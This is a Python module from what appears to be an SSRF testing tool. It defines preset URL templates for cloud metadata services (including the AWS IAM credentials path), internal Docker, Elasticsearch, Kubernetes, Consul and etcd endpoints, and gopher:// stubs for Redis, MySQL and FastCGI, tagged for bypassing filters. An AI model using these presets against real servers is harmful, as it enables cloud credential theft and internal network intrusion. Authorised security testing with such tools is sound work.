"""Category G: cloud metadata and internal-service URL presets.

These presets are string templates only.  They never fetch credentials, open
connections, or probe any of the listed services.
"""

from __future__ import annotations

from .base import Transform


class PresetAWSIMDSv1(Transform):
    id = "preset_aws_imdsv1"
    name = "AWS IMDSv1 元数据"
    category = "cloud"
    description = "生成 AWS EC2 实例元数据服务 v1 的基础路径。"
    applicable_when = ["metadata_blocked", "private_ip_blocked"]
    protocol_scope = ["http", "https"]
    output_protocols = ["http"]
    risk_note = "仅模板；是否可访问取决于实例元数据服务配置（IMDSv1 是否启用）与授权范围。"
    blocked_by = ["dot_filtered"]
    example = "http://169.254.169.254/latest/meta-data/"

    def apply(self, target: str) -> str:
        return "http://169.254.169.254/latest/meta-data/"


class PresetAWSIAMCredentials(Transform):
    id = "preset_aws_iam_credentials"
    name = "AWS IAM 角色凭据路径"
    category = "cloud"
    description = "生成 AWS 元数据中角色临时凭据的路径模板。"
    applicable_when = ["metadata_blocked", "private_ip_blocked"]
    protocol_scope = ["http", "https"]
    output_protocols = ["http"]
    risk_note = "只生成路径；不自动枚举角色名、不发送请求、不读取凭据。"
    blocked_by = ["dot_filtered"]
    example = "http://169.254.169.254/latest/meta-data/iam/security-credentials/"

    def apply(self, target: str) -> str:
        return "http://169.254.169.254/latest/meta-data/iam/security-credentials/"


class PresetAWSIMDSv2Hint(Transform):
    id = "preset_aws_imdsv2_hint"
    name = "AWS IMDSv2 请求头提示"
    category = "cloud"
    description = "生成 AWS IMDSv2 所需的 X-aws-ec2-metadata-token 请求头占位提示。"
    applicable_when = ["metadata_blocked"]
    protocol_scope = ["any"]
    output_protocols = ["preserve"]
    hint_only = True
    risk_note = "IMDSv2 要求先通过 PUT 获取会话令牌，再携带令牌请求元数据；本工具只提示头名称，不发送任何请求。"
    example = "X-aws-ec2-metadata-token: {TOKEN}"

    def apply(self, target: str) -> str:
        return "X-aws-ec2-metadata-token: {TOKEN}"


class PresetGCPMetadata(Transform):
    id = "preset_gcp_metadata"
    name = "GCP 元数据"
    category = "cloud"
    description = "生成 GCP Compute Engine 元数据服务的 v1 基础路径。"
    applicable_when = ["metadata_blocked", "private_ip_blocked"]
    protocol_scope = ["http", "https"]
    output_protocols = ["http"]
    risk_note = "GCP 元数据通常要求 Metadata-Flavor: Google 请求头；只生成 URL，不添加请求头、不发送请求。"
    blocked_by = ["dot_filtered"]
    example = "http://metadata.google.internal/computeMetadata/v1/"

    def apply(self, target: str) -> str:
        return "http://metadata.google.internal/computeMetadata/v1/"


class PresetAzureMetadata(Transform):
    id = "preset_azure_metadata"
    name = "Azure 元数据"
    category = "cloud"
    description = "生成 Azure Instance Metadata Service 的实例信息路径及 API 版本。"
    applicable_when = ["metadata_blocked", "private_ip_blocked"]
    protocol_scope = ["http", "https"]
    output_protocols = ["http"]
    risk_note = "Azure 元数据通常要求 Metadata: true 请求头；只生成 URL，不添加请求头。"
    blocked_by = ["dot_filtered"]
    example = "http://169.254.169.254/metadata/instance?api-version=2021-02-01"

    def apply(self, target: str) -> str:
        return "http://169.254.169.254/metadata/instance?api-version=2021-02-01"


class PresetAliyunMetadata(Transform):
    id = "preset_aliyun_metadata"
    name = "阿里云元数据"
    category = "cloud"
    description = "生成阿里云 ECS 元数据服务的基础路径。"
    applicable_when = ["metadata_blocked", "private_ip_blocked"]
    protocol_scope = ["http", "https"]
    output_protocols = ["http"]
    risk_note = "仅适用于阿里云 ECS 环境；不同实例类型或加固模式可能需要额外请求头。"
    blocked_by = ["dot_filtered"]
    example = "http://100.100.100.200/latest/meta-data/"

    def apply(self, target: str) -> str:
        return "http://100.100.100.200/latest/meta-data/"


class PresetTencentMetadata(Transform):
    id = "preset_tencent_metadata"
    name = "腾讯云元数据"
    category = "cloud"
    description = "生成腾讯云 CVM 元数据服务的基础路径。"
    applicable_when = ["metadata_blocked", "private_ip_blocked"]
    protocol_scope = ["http", "https"]
    output_protocols = ["http"]
    risk_note = "仅适用于腾讯云环境；部分实例类型使用不同元数据地址。"
    blocked_by = ["dot_filtered"]
    example = "http://metadata.tencentyun.com/latest/meta-data/"

    def apply(self, target: str) -> str:
        return "http://metadata.tencentyun.com/latest/meta-data/"


class PresetDockerAPI(Transform):
    id = "preset_docker_api"
    name = "Docker API 容器列表"
    category = "cloud"
    description = "生成未加密 Docker Engine API 的容器列表路径模板。"
    applicable_when = ["private_ip_blocked", "localhost_blocked"]
    protocol_scope = ["http", "https"]
    output_protocols = ["http"]
    risk_note = "仅模板；2375 端口通常是未认证的 Docker API，是否开放与授权范围需自行确认。"
    blocked_by = ["dot_filtered", "colon_filtered"]
    example = "http://127.0.0.1:2375/containers/json"

    def apply(self, target: str) -> str:
        return "http://127.0.0.1:2375/containers/json"


class PresetRedis(Transform):
    id = "preset_redis"
    name = "Redis gopher 模板"
    category = "cloud"
    description = "生成 gopher://127.0.0.1:6379/_INFO 的基础探测字符串。"
    applicable_when = ["private_ip_blocked", "localhost_blocked"]
    protocol_scope = ["gopher"]
    output_protocols = ["gopher"]
    risk_note = "只包含 INFO 命令骨架，不提供写文件、认证绕过或具体利用 payload；gopher 支持取决于客户端。"
    blocked_by = ["dot_filtered", "colon_filtered"]
    example = "gopher://127.0.0.1:6379/_INFO"

    def apply(self, target: str) -> str:
        return "gopher://127.0.0.1:6379/_INFO"


class PresetMySQL(Transform):
    id = "preset_mysql"
    name = "MySQL gopher 占位"
    category = "cloud"
    description = "生成 MySQL 默认端口上的 gopher 占位字符串，后续载荷需手工补充。"
    applicable_when = ["private_ip_blocked", "localhost_blocked"]
    protocol_scope = ["gopher"]
    output_protocols = ["gopher"]
    risk_note = "仅协议与端口占位，不包含 MySQL 认证或查询 payload，不构造利用链。"
    blocked_by = ["dot_filtered", "colon_filtered"]
    example = "gopher://127.0.0.1:3306/_..."

    def apply(self, target: str) -> str:
        return "gopher://127.0.0.1:3306/_..."


class PresetFastCGI(Transform):
    id = "preset_fastcgi"
    name = "FastCGI gopher 占位"
    category = "cloud"
    description = "生成 FastCGI 默认端口上的 gopher 占位字符串。"
    applicable_when = ["private_ip_blocked", "localhost_blocked"]
    protocol_scope = ["gopher"]
    output_protocols = ["gopher"]
    risk_note = "仅协议与端口占位，不包含 FastCGI 记录或 PHP-FPM 利用 payload。"
    blocked_by = ["dot_filtered", "colon_filtered"]
    example = "gopher://127.0.0.1:9000/_..."

    def apply(self, target: str) -> str:
        return "gopher://127.0.0.1:9000/_..."


class PresetElasticsearch(Transform):
    id = "preset_elasticsearch"
    name = "Elasticsearch 索引列表"
    category = "cloud"
    description = "生成 Elasticsearch 默认端口上的索引列表路径模板。"
    applicable_when = ["private_ip_blocked", "localhost_blocked"]
    protocol_scope = ["http", "https"]
    output_protocols = ["http"]
    risk_note = "只生成 URL，不枚举索引内容、不读取数据。"
    blocked_by = ["dot_filtered", "colon_filtered"]
    example = "http://127.0.0.1:9200/_cat/indices"

    def apply(self, target: str) -> str:
        return "http://127.0.0.1:9200/_cat/indices"


class PresetKubernetes(Transform):
    id = "preset_kubernetes"
    name = "Kubernetes kubelet pods"
    category = "cloud"
    description = "生成 kubelet 只读端口上的 /pods 路径模板。"
    applicable_when = ["private_ip_blocked", "localhost_blocked"]
    protocol_scope = ["http", "https"]
    output_protocols = ["http"]
    risk_note = "10250 通常需要 TLS 客户端证书；10255 只读端口在新版本中可能关闭。只生成 URL。"
    blocked_by = ["dot_filtered", "colon_filtered"]
    example = "http://127.0.0.1:10250/pods"

    def apply(self, target: str) -> str:
        return "http://127.0.0.1:10250/pods"


class PresetConsul(Transform):
    id = "preset_consul"
    name = "Consul Agent 信息"
    category = "cloud"
    description = "生成 Consul 默认 HTTP 端口上的 agent 自检路径模板。"
    applicable_when = ["private_ip_blocked", "localhost_blocked"]
    protocol_scope = ["http", "https"]
    output_protocols = ["http"]
    risk_note = "只生成 URL，不修改或读取 Consul 数据。"
    blocked_by = ["dot_filtered", "colon_filtered"]
    example = "http://127.0.0.1:8500/v1/agent/self"

    def apply(self, target: str) -> str:
        return "http://127.0.0.1:8500/v1/agent/self"


class PresetEtcd(Transform):
    id = "preset_etcd"
    name = "etcd 版本接口"
    category = "cloud"
    description = "生成 etcd 默认客户端端口上的 /version 模板。"
    applicable_when = ["private_ip_blocked", "localhost_blocked"]
    protocol_scope = ["http", "https"]
    output_protocols = ["http"]
    risk_note = "只生成 URL，不访问或修改 etcd 键值。"
    blocked_by = ["dot_filtered", "colon_filtered"]
    example = "http://127.0.0.1:2379/version"

    def apply(self, target: str) -> str:
        return "http://127.0.0.1:2379/version"


class PresetCommonPorts(Transform):
    id = "preset_common_ports"
    name = "常见内网端口占位"
    category = "cloud"
    description = "生成 http://127.0.0.1:{PORT}/，供手工替换常见内网服务端口。"
    applicable_when = ["private_ip_blocked", "localhost_blocked"]
    protocol_scope = ["http", "https"]
    output_protocols = ["http"]
    risk_note = "端口列表仅作知识提示：80/443/8080/8000/6379/3306/9000/2375；本工具不做端口扫描或探测。"
    blocked_by = ["dot_filtered"]
    example = "http://127.0.0.1:{PORT}/"

    def apply(self, target: str) -> str:
        return "http://127.0.0.1:{PORT}/"


TRANSFORMS = [
    PresetAWSIMDSv1,
    PresetAWSIAMCredentials,
    PresetAWSIMDSv2Hint,
    PresetGCPMetadata,
    PresetAzureMetadata,
    PresetAliyunMetadata,
    PresetTencentMetadata,
    PresetDockerAPI,
    PresetRedis,
    PresetMySQL,
    PresetFastCGI,
    PresetElasticsearch,
    PresetKubernetes,
    PresetConsul,
    PresetEtcd,
    PresetCommonPorts,
]
